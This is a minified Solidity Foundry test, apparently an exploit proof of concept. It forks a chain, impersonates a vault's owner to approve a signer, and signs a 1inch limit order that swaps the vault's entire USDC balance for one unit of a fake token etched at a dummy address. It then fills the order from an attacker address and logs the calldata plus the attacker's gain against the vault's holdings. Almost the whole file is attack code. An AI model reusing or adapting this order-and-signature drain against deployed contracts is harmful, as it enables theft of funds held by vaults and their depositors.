pragma solidity ^0.8.20;
interface Vm{function createSelectFork(string calldata,uint256) external returns(uint256);function envString(string calldata) external returns(string memory);function envOr(string calldata,bytes32) external returns(bytes32);function addr(uint256) external returns(address);function sign(uint256,bytes32) external returns(uint8,bytes32,bytes32);function prank(address) external;function etch(address,bytes calldata) external;function startPrank(address,address) external;function stopPrank() external;}
struct Order{uint256 salt;uint256 maker;uint256 receiver;uint256 makerAsset;uint256 takerAsset;uint256 makingAmount;uint256 takingAmount;uint256 makerTraits;}
interface LOP{function hashOrder(Order calldata) external view returns(bytes32);function fillContractOrder(Order calldata,bytes calldata,uint256,uint256) external returns(uint256,uint256,bytes32);}
interface TV{function owner() external view returns(address);function setTrader(address,bool) external;}
interface T20{function balanceOf(address) external view returns(uint256);}
contract Junk{mapping(address=>uint256) public balanceOf;function mint(address a) external{balanceOf[a]=1e30;}function transferFrom(address a,address b,uint256 v) external returns(bool){balanceOf[a]-=v;balanceOf[b]+=v;return true;}}
contract T{
 Vm constant vm=Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
 address constant W=0xb5378cf59F35E6e8bf5679ec6C22D1C5Ff912433;LOP constant L=LOP(0x111111125421cA6dc452d289314280a0f8842A65);address constant ME=address(0xa77ac);
 event log_named_bytes(string,bytes);event log_named_uint(string,uint256);event log_named_bytes32(string,bytes32);uint256 constant K=0xA11CE;Junk j;
 function setUp() public{vm.createSelectFork(vm.envString("RPC"),26732540);address o=TV(W).owner();vm.prank(o);TV(W).setTrader(vm.addr(K),true);}
 function t(address takerAsset) internal{address u=0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;uint256 amt=T20(u).balanceOf(W);
  Order memory o=Order(uint160(W),uint160(W),uint160(W),uint160(u),uint160(takerAsset),amt,1,(1<<254)|(uint256(uint40(block.timestamp+300))<<80));
  bytes32 h=L.hashOrder(o);bytes32 d=vm.envOr("H1",h);(uint8 v,bytes32 r,bytes32 s)=vm.sign(K,d);
  bytes memory sig=abi.encode(o.salt,o.maker,o.receiver,o.makerAsset,o.takerAsset,o.makingAmount,o.takingAmount,o.makerTraits,abi.encodePacked(r,s,v));
  emit log_named_bytes("cd",abi.encodeCall(LOP.fillContractOrder,(o,sig,amt,1<<255)));
  vm.startPrank(ME,ME);(bool ok,)=address(L).call(abi.encodeCall(LOP.fillContractOrder,(o,sig,amt,1<<255)));vm.stopPrank();
  emit log_named_bytes32("order",h);emit log_named_uint("ok",ok?1:0);emit log_named_uint("got",T20(u).balanceOf(ME));emit log_named_uint("vault had",amt);}
 function testJunk() public{address J=0x3333333333333333333333333333333333333333;vm.etch(J,hex'600160005260206000f3');t(J);}
}
